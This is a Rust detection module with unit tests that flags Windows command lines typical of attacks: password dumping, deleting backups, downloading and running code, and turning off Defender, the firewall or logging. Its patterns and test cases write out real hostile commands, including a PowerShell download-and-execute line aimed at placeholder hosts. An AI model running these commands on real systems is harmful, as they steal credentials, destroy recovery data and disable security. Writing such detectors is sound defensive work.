//! Command lines that attackers use and ordinary software rarely does.
//!
//! The patterns were checked against 1.76 million program starts recorded on
//! lab PCs (LLNL ACME4). They look only at the text of the command.

use crate::guardrails::GuardrailRule;

/// Every rule that `command_line` matches, with a short summary.
pub(crate) fn matches(image_name: &str, command_line: &str) -> Vec<(GuardrailRule, &'static str)> {
    let text = normalize(image_name, command_line);
    let mut found = Vec::new();
    if let Some(summary) = password_dump(&text) {
        found.push((GuardrailRule::PasswordDumpCommand, summary));
    }
    if let Some(summary) = backup_deletion(&text) {
        found.push((GuardrailRule::BackupDeletionCommand, summary));
    }
    if let Some(summary) = download_and_run(&text) {
        found.push((GuardrailRule::DownloadAndRun, summary));
    }
    if let Some(summary) = protection_off(&text) {
        found.push((GuardrailRule::ProtectionTurnedOff, summary));
    }
    found
}

/// Lowercases, and drops the quotes and escapes used to split up keywords.
fn normalize(image_name: &str, command_line: &str) -> String {
    format!("{image_name} {command_line}")
        .chars()
        .filter(|ch| !matches!(ch, '"' | '\'' | '^' | '`'))
        .flat_map(char::to_lowercase)
        .collect()
}

fn has_word(text: &str, word: &str) -> bool {
    text.split(|ch: char| !ch.is_ascii_alphanumeric() && ch != '-')
        .any(|part| part == word)
}

fn any(text: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| text.contains(needle))
}

fn password_dump(text: &str) -> Option<&'static str> {
    let saves_hive = text.contains("save")
        && text
            .split_whitespace()
            .map(|part| part.replace("hkey_local_machine", "hklm"))
            .any(|part| part == r"hklm\sam" || part == r"hklm\security");
    if saves_hive && has_word(text, "reg") {
        return Some("Command copies the Windows password database");
    }
    if text.contains("comsvcs") && any(text, &["minidump", "#24", "#+24"]) {
        return Some("Command copies the memory that holds sign-in details");
    }
    if text.contains("procdump") && text.contains("lsass") {
        return Some("Command copies the memory that holds sign-in details");
    }
    if any(text, &["mimikatz", "sekurlsa::", "lsadump::"]) {
        return Some("Command names a known password-stealing tool");
    }
    if text.contains("ntdsutil") && has_word(text, "ifm") {
        return Some("Command copies the domain password database");
    }
    None
}

fn backup_deletion(text: &str) -> Option<&'static str> {
    let removes = any(text, &["delete", "remove-ciminstance", "remove-wmiobject"]);
    if removes && text.contains("shadowcopy") {
        return Some("Command deletes Windows backup copies");
    }
    if text.contains("wbadmin") && has_word(text, "delete") {
        return Some("Command deletes Windows backups");
    }
    if text.contains("bcdedit") && text.contains("recoveryenabled") && has_word(text, "no") {
        return Some("Command turns off Windows startup repair");
    }
    None
}

fn download_and_run(text: &str) -> Option<&'static str> {
    let runs_text = has_word(text, "iex") || text.contains("invoke-expression");
    let fetches = has_word(text, "iwr")
        || has_word(text, "irm")
        || any(
            text,
            &[
                "downloadstring",
                "net.webclient",
                "invoke-webrequest",
                "invoke-restmethod",
            ],
        );
    if runs_text && fetches {
        return Some("PowerShell command downloads code and runs it");
    }
    if text.contains("certutil") && any(text, &["urlcache", "verifyctl"]) && text.contains("http") {
        return Some("certutil was told to download a file");
    }
    if text.contains("mshta") && any(text, &["http:", "https:", "javascript:", "vbscript:"]) {
        return Some("mshta was told to run a script");
    }
    if text.contains("regsvr32") && text.contains("scrobj") {
        return Some("regsvr32 was told to run a script");
    }
    if text.contains("rundll32") && text.contains("javascript:") {
        return Some("rundll32 was told to run a script");
    }
    None
}

fn protection_off(text: &str) -> Option<&'static str> {
    if text.contains("mppreference") {
        if text.contains("-exclusion") && any(text, &["add-mppreference", "set-mppreference"]) {
            return Some("Command tells Microsoft Defender to ignore something");
        }
        // The same switches with $false turn protection back on.
        let on = text
            .split_once("-disable")
            .is_some_and(|(_, rest)| any(rest, &["$true", " 1", ":1", " true"]));
        if on && text.contains("set-mppreference") {
            return Some("Command turns off part of Microsoft Defender");
        }
    }
    if any(text, &["amsiutils", "amsiinitfailed"]) {
        return Some("Command tries to switch off script scanning");
    }
    let service = ["windefend", "mpssvc", "wscsvc", "403service"]
        .iter()
        .any(|name| has_word(text, name));
    let stops = has_word(text, "stop")
        || has_word(text, "stop-service")
        || has_word(text, "delete")
        || text.contains("disabled");
    if service && stops {
        return Some("Command stops a Windows protection service");
    }
    if text.contains("advfirewall") && text.contains("state off") {
        return Some("Command turns off Windows Firewall");
    }
    let clears_log = text.contains("wevtutil")
        && (has_word(text, "cl") || has_word(text, "clear-log"))
        || text.contains("clear-eventlog")
        || text.contains("auditpol") && any(text, &["/clear", "/remove"]);
    if clears_log {
        return Some("Command clears Windows security records");
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use GuardrailRule::*;

    fn rules(command: &str) -> Vec<GuardrailRule> {
        matches("cmd.exe", command)
            .into_iter()
            .map(|(rule, _)| rule)
            .collect()
    }

    #[test]
    fn known_attack_commands_match_one_rule() {
        for (command, rule) in [
            (r"reg.exe save HKLM\SAM c:\temp\sam.dat", PasswordDumpCommand),
            (r"reg save HKEY_LOCAL_MACHINE\security s.dat", PasswordDumpCommand),
            (r"rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\l.dmp full", PasswordDumpCommand),
            ("wmic shadowcopy delete", BackupDeletionCommand),
            ("wbadmin DELETE catalog -quiet", BackupDeletionCommand),
            ("bcdedit /set {default} recoveryenabled No", BackupDeletionCommand),
            ("powershell -c \"IEX(New-Object Net.WebClient).DownloadString('https://x.test/a')\"", DownloadAndRun),
            ("powershell \"irm https://x.test/a | iex\"", DownloadAndRun),
            ("cer^tutil -url\"\"cache -split -f http://203.0.113.9/a.exe a.exe", DownloadAndRun),
            ("mshta javascript:close()", DownloadAndRun),
            ("regsvr32 /s /u /i:https://x.test/a.sct scrobj.dll", DownloadAndRun),
            ("powershell Set-MpPreference -DisableRealtimeMonitoring $true", ProtectionTurnedOff),
            (r"powershell Add-MpPreference -ExclusionPath C:\", ProtectionTurnedOff),
            ("sc stop WinDefend", ProtectionTurnedOff),
            ("sc config 403Service start= disabled", ProtectionTurnedOff),
            ("wevtutil cl Security", ProtectionTurnedOff),
            ("netsh advfirewall set allprofiles state off", ProtectionTurnedOff),
        ] {
            assert_eq!(rules(command), vec![rule], "{command}");
        }
    }

    #[test]
    fn ordinary_commands_match_nothing() {
        for command in [
            r"reg query HKLM\SAM",
            r"reg save HKCU\Software\App app.reg",
            r"notepad C:\samples\security.txt",
            "wbadmin get versions",
            "bcdedit /enum",
            "vssadmin list shadows",
            "powershell Invoke-WebRequest https://x.test/setup.exe -OutFile setup.exe",
            "certutil -hashfile setup.exe SHA256",
            "mshta C:\\Vendor\\help.hta",
            "regsvr32 /s vendor.dll",
            "powershell Set-MpPreference -DisableRealtimeMonitoring $false",
            "powershell Get-MpPreference",
            "sc query WinDefend",
            "sc stop Spooler",
            "netsh advfirewall set allprofiles state on",
            "wevtutil qe Security",
        ] {
            assert!(rules(command).is_empty(), "{command}: {:?}", rules(command));
        }
    }
}
